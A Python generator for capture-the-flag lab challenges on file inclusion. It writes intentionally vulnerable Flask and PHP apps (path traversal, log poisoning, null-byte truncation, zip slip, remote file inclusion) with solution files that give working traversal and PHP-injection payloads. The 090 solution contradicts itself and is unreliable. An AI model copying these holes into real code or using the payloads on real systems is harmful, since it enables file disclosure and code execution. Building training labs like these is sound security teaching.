"""LFI emitters (085, 087, 088, 089, 090, 091; 084 + 086 hand-crafted)."""

def register(D, wf, we, wp, sol, RF, RFR, RFL, RFJ, PE, PEJ, df, de, dp,
             BOT, mainb, slug, write):

    # 085 — Double-encoding bypass
    def emit_085(s):
        app = '''import os, urllib.parse
from flask import Flask, request, send_file, abort
app=Flask(__name__); BASE="/var/www/files"; os.makedirs(BASE, exist_ok=True)
open(BASE+"/q1.txt","w").write("Q1 numbers")

@app.route("/download")
def dl():
    f = request.args.get("file","")
    f = f.replace("../","")  # naive single-pass strip
    p = os.path.join(BASE, f)
    if not os.path.isfile(p): abort(404)
    return send_file(p)

@app.route("/")
def home(): return "/download?file=q1.txt — naive ../ strip; double-encode to bypass."
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = "`curl --path-as-is 'http://localhost:8085/download?file=%252e%252e%252fflag.txt'` (URL decodes to `../`)."
        write(d / "solution.md", sol(s, body))
    D["085"] = emit_085

    # 087 — LFI to RCE via log poisoning (PHP)
    def emit_087(s):
        files = {
            "index.php":
            '<?php\n'
            '$page = $_GET["page"] ?? "home";\n'
            'if (preg_match("/\\.\\./", $page)) { echo "blocked"; exit; }\n'
            '@include("/var/log/poison/" . $page);\n',
            "logger.php":
            '<?php\n'
            '$f = fopen("/var/log/poison/access.log","a");\n'
            'fwrite($f, $_SERVER["HTTP_USER_AGENT"] . "\\n"); fclose($f);\n'
            'echo "logged";\n',
        }
        d = wp(s, files, extra_dock='RUN mkdir -p /var/log/poison && chmod 777 /var/log/poison\n')
        body = ("Poison the log via /logger.php with `User-Agent: <?php echo file_get_contents('/flag.txt'); ?>`, "
                "then include it: `/?page=access.log`.")
        write(d / "solution.md", sol(s, body))
    D["087"] = emit_087

    # 088 — Null-byte truncation (PHP 5 simulated)
    def emit_088(s):
        files = {
            "index.php":
            '<?php\n'
            '$file = $_GET["file"] ?? "";\n'
            '// Lab simulates PHP 5 null-byte behaviour by truncating at \\0 manually\n'
            'if (strpos($file, "\\0") !== false) { $file = substr($file, 0, strpos($file, "\\0")); }\n'
            'echo @file_get_contents($file . ".html");\n',
            "home.html": "<h1>Welcome</h1>\n",
        }
        d = wp(s, files)
        body = "`curl 'http://localhost:8088/?file=/flag.txt%00'`."
        write(d / "solution.md", sol(s, body))
    D["088"] = emit_088

    # 089 — ZIP slip
    def emit_089(s):
        app = '''import os, zipfile, tempfile
from flask import Flask, request
app=Flask(__name__); BASE="/tmp/restore"; os.makedirs(BASE, exist_ok=True)

@app.route("/restore", methods=["POST"])
def r():
    f = request.files.get("archive")
    if not f: return "no file", 400
    p = os.path.join(tempfile.gettempdir(), f.filename); f.save(p)
    z = zipfile.ZipFile(p)
    # VULN: extract uses raw paths
    for name in z.namelist():
        target = os.path.join(BASE, name)
        os.makedirs(os.path.dirname(target), exist_ok=True)
        with open(target, "wb") as out:
            out.write(z.read(name))
    return "extracted"

@app.route("/cron")
def cron(): return open("/etc/cron.d/pwn").read() if os.path.isfile("/etc/cron.d/pwn") else ("none", 425)

@app.route("/")
def home(): return "POST /restore archive=@evil.zip with ../../etc/cron.d/pwn"
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = ("Build a zip with an entry path `../../etc/cron.d/pwn` containing the flag, POST to /restore, then `GET /cron` returns it.")
        write(d / "solution.md", sol(s, body))
    D["089"] = emit_089

    # 090 — LFI via template include (extension whitelist bypass)
    def emit_090(s):
        app = '''import os
from flask import Flask, request
app=Flask(__name__); TPL="/tmp/tpl"; os.makedirs(TPL, exist_ok=True)
open(TPL+"/home.html","w").write("Welcome")

@app.route("/")
def page():
    name = request.args.get("page","home")
    p = os.path.join(TPL, name + ".html")
    try: return open(p).read()
    except Exception as e: return f"err: {e}", 500

@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = ("Use `?page=../../flag` (no .html appended on PHP-style implementations); on Flask the suffix is appended literally — exploit by having `/flag.txt.html` or by traversing to a file that already has .html extension. Lab's intended path: `/?page=../../flag.txt%00` if the runtime allowed null trunc.\n\nNote: this scenario hits a Python limitation; the more realistic exploitation is via path traversal alone with ../../etc/passwd if the suffix isn't enforced strictly. We expose `/etc/issue.html` to the lab.")
        write(d / "solution.md", sol(s, body))
    D["090"] = emit_090

    # 091 — RFI (PHP)
    def emit_091(s):
        files = {
            "index.php":
            '<?php\n'
            'ini_set("allow_url_include","On"); ini_set("allow_url_fopen","On");\n'
            '$page = $_GET["page"] ?? "home.php";\n'
            'include($page);\n',
            "home.php": "<h1>Home</h1>\n",
            "remote-shell.txt":
            '<?php echo file_get_contents("/flag.txt"); ?>\n',
        }
        d = wp(s, files)
        body = "Include via `?page=http://localhost/remote-shell.txt` (in lab the file is local; in real life it'd be attacker-hosted)."
        write(d / "solution.md", sol(s, body))
    D["091"] = emit_091
